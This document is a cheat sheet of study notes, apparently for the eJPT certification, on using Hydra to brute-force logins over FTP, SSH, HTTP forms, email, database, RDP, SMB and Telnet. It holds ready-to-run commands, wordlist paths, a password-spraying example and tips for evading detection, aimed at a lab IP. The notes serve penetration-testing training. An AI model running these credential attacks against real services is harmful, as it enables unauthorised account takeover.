# Hydra - Password Brute Forcing

## What is Hydra?

Hydra is a fast, parallelised login cracker used to brute force credentials against network services. It tries username/password combinations automatically until it finds a match.

**When to use it:** You have a login service exposed (SSH, FTP, HTTP, etc.) and want to test weak or default credentials.

---

## Basic Syntax

```
hydra -l <username> -P <wordlist> <target> <service>
hydra -L <userlist> -P <wordlist> <target> <service>
```

|Flag|Meaning|
|---|---|
|`-l`|Single username (lowercase L)|
|`-L`|File containing list of usernames|
|`-p`|Single password|
|`-P`|File containing list of passwords|
|`-s`|Custom port (if service is on non-default port)|
|`-t`|Number of parallel threads (default 16)|
|`-f`|Stop after first valid login found|
|`-v`|Verbose — show attempts in real time|
|`-V`|Very verbose — show every attempt|
|`-o`|Save output to a file|

---

## Examples by Service

### FTP (port 21)

```bash
# Single username, password wordlist
hydra -l mark -P /usr/share/wordlists/rockyou.txt 10.113.174.107 ftp

# Alternative URL-style syntax (equivalent)
hydra -l mark -P /usr/share/wordlists/rockyou.txt ftp://10.113.174.107

# FTP on a non-standard port
hydra -l mark -P /usr/share/wordlists/rockyou.txt -s 2121 10.113.174.107 ftp
```

### SSH (port 22)

```bash
# Single username
hydra -l frank -P /usr/share/wordlists/rockyou.txt 10.113.174.107 ssh

# Username list (credential stuffing style)
hydra -L users.txt -P passwords.txt 10.113.174.107 ssh

# Reduce threads to avoid lockouts or detection (slower but quieter)
hydra -l frank -P /usr/share/wordlists/rockyou.txt -t 4 10.113.174.107 ssh

# SSH on a non-standard port
hydra -l frank -P /usr/share/wordlists/rockyou.txt -s 2222 10.113.174.107 ssh
```

### HTTP (Web Login Forms)

```bash
# HTTP POST form brute force
# Syntax: http-post-form "/path:param1=^USER^&param2=^PASS^:F=failure_string"
# inspect > check 'name' attributes and amend 'username' and 'password if necessary 
hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.113.174.107 http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid credentials"

# HTTP GET form
hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.113.174.107 http-get-form "/login:username=^USER^&password=^PASS^:F=Login failed"

# HTTP Basic Auth (e.g. router admin panel)
hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.113.174.107 http-get /
```

> **Note:** For HTTP forms you need 3 things: the form path, the POST parameters, and a string that appears on a **failed** login (the `F=` part). Use Burp Suite or browser DevTools to find these.

### Other Common Services

```bash
# IMAP (email, port 143)
hydra -l lazie -P /usr/share/wordlists/rockyou.txt 10.113.174.107 imap

# SMTP (email sending, port 25)
hydra -l lazie -P /usr/share/wordlists/rockyou.txt 10.113.174.107 smtp

# POP3 (email, port 110)
hydra -l lazie -P /usr/share/wordlists/rockyou.txt 10.113.174.107 pop3

# MySQL (port 3306)
hydra -l root -P /usr/share/wordlists/rockyou.txt 10.113.174.107 mysql

# RDP (Windows Remote Desktop, port 3389)
hydra -l administrator -P /usr/share/wordlists/rockyou.txt 10.113.174.107 rdp

# SMB (Windows file sharing, port 445)
hydra -l administrator -P /usr/share/wordlists/rockyou.txt 10.113.174.107 smb

# Telnet (port 23)
hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.113.174.107 telnet
```

---

## Useful Flag Combos

```bash
# Stop at first success, save results to file, verbose output
hydra -l mark -P /usr/share/wordlists/rockyou.txt -f -o hydra_results.txt -v 10.113.174.107 ssh

# Try a single password against many usernames (password spraying)
hydra -L users.txt -p Password123 10.113.174.107 ssh

# Try a single username/password pair (manual check)
hydra -l admin -p admin 10.113.174.107 ftp
```

---

## Common Wordlists on Kali/Parrot

|Path|Use case|
|---|---|
|`/usr/share/wordlists/rockyou.txt`|General passwords (most common)|
|`/usr/share/wordlists/metasploit/unix_passwords.txt`|Unix-style passwords|
|`/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000.txt`|Quick top-1000 test|
|`/usr/share/seclists/Usernames/top-usernames-shortlist.txt`|Common usernames|

> If `rockyou.txt` is compressed, unzip it first:
> 
> ```bash
> gunzip /usr/share/wordlists/rockyou.txt.gz
> ```

---

## eJPT Tips

- Always **enumerate first** — find open ports with Nmap before running Hydra. Only brute force services you've confirmed are running.
- Use `-f` to stop after the first hit so you don't waste time.
- Lower thread count (`-t 4`) on SSH to avoid being blocked or causing crashes on fragile lab machines.
- If you find a **username** during enumeration (e.g. from a web page, FTP banner, or SMB), use `-l` with that specific name rather than a full user list — much faster.
- HTTP form attacks require inspecting the login request first (right-click → Inspect → Network tab, or use Burp Suite).
- Hydra output looks like this when it succeeds:
    
    ```
    [22][ssh] host: 10.113.174.107   login: frank   password: password123
    ```